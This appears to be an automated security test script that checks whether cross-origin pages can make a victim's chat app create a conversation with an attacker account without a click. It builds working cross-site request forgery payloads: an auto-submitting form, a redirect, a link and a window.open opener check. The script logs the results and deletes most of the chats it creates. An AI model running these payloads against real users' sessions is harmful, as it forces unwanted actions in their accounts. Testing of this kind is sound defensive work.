// S10-01 in a browser: does an address of another origin begin a chat and admit a stranger, with no press in the cabinet?
import { launch, person, open, say, second, evil, site, sleep, state, store, made } from './lib.mjs';
open('01-chat-link');
const browser = await launch();
say('chromium', browser.version());
const a = await person(browser, 't.symonenko');
const orgsA = async () => (await a.api.get('/api/v1/auth/context')).json.user && (await a.api.get('/api/v1/auth/context')).json.organizations.map(o => `${o.code}:${o.access}`).join(' ');
say('attacker', a.id, 'organizations before:', await orgsA());
await a.context.close();
state.ids ??= {}; state.ids['t.symonenko'] = a.id; store();

const v = await person(browser, 't.koval');
state.ids['t.koval'] = v.id; store();
const list = async org => ((await v.api.get(`/o/${org}/api/v1/chats`)).json ?? []);
const flat = l => (Array.isArray(l) ? l : l.items ?? []);
const before = flat(await list('ORG'));
say('victim', v.id, 'chats before', before.length, 'with the attacker:', before.filter(c => JSON.stringify(c).includes(a.id)).length);

const target = `${site}/o/ORG/chats?with=${a.id}`;
const s = await second({
    '/link': `<a id=x href="${target}">report</a>`,
    '/open': `<button id=x onclick="window.w=window.open('${target}');setTimeout(()=>{let r;try{r=String(w.closed)+' '+w.length}catch(e){r=e.name}document.title='opener sees '+r},4000)">b</button>`,
    '/form': `<form id=f method=get action="${site}/o/ORG/chats"><input name=with value="${a.id}"></form><script>f.submit()</script>`,
    '/redirect': (q, r) => { r.writeHead(302, { Location: target }); r.end(); },
});
for (const way of ['link', 'redirect', 'form', 'open']) {
    v.seen.take();
    const page = await v.context.newPage();
    await page.goto(`${evil}/${way}`).catch(e => say('goto', e.message.slice(0, 100)));
    let shown = page;
    if (way === 'link') await page.click('#x');
    if (way === 'open') { const p = v.context.waitForEvent('page'); await page.click('#x'); shown = await p; }
    await sleep(6000);
    const got = v.seen.take();
    say(way, '| landed', shown.url(), '| writes without a press:', got.posts.filter(p => p.includes('/chats')), '| title of the opener:', await page.title());
    const opener = await shown.evaluate(() => String(window.opener)).catch(e => e.message); say('  window.opener in the cabinet:', opener);
    const now = flat(await list('ORG')).filter(c => JSON.stringify(c).includes(a.id));
    say('  chats with the attacker now', now.map(c => c.id));
    await shown.screenshot({ path: `/out/01-${way}.png` });
    for (const c of now) if (!before.some(b => b.id === c.id)) {
        if (way === 'open') { state.chat = c.id; made('chat', 'ORG', c.id, 't.koval'); say('  kept for the next probes'); }
        else say('  deleted', (await v.api.del(`/o/ORG/api/v1/chats/${c.id}`)).status);
    }
    await page.close(); if (shown !== page) await shown.close();
}
await v.keep(); await v.context.close();
const b2 = await person(browser, 't.symonenko');
say('attacker organizations after:', (await b2.api.get('/api/v1/auth/context')).json.organizations.map(o => `${o.code}:${o.access}`).join(' '));
await b2.keep();
s.close(); await browser.close();
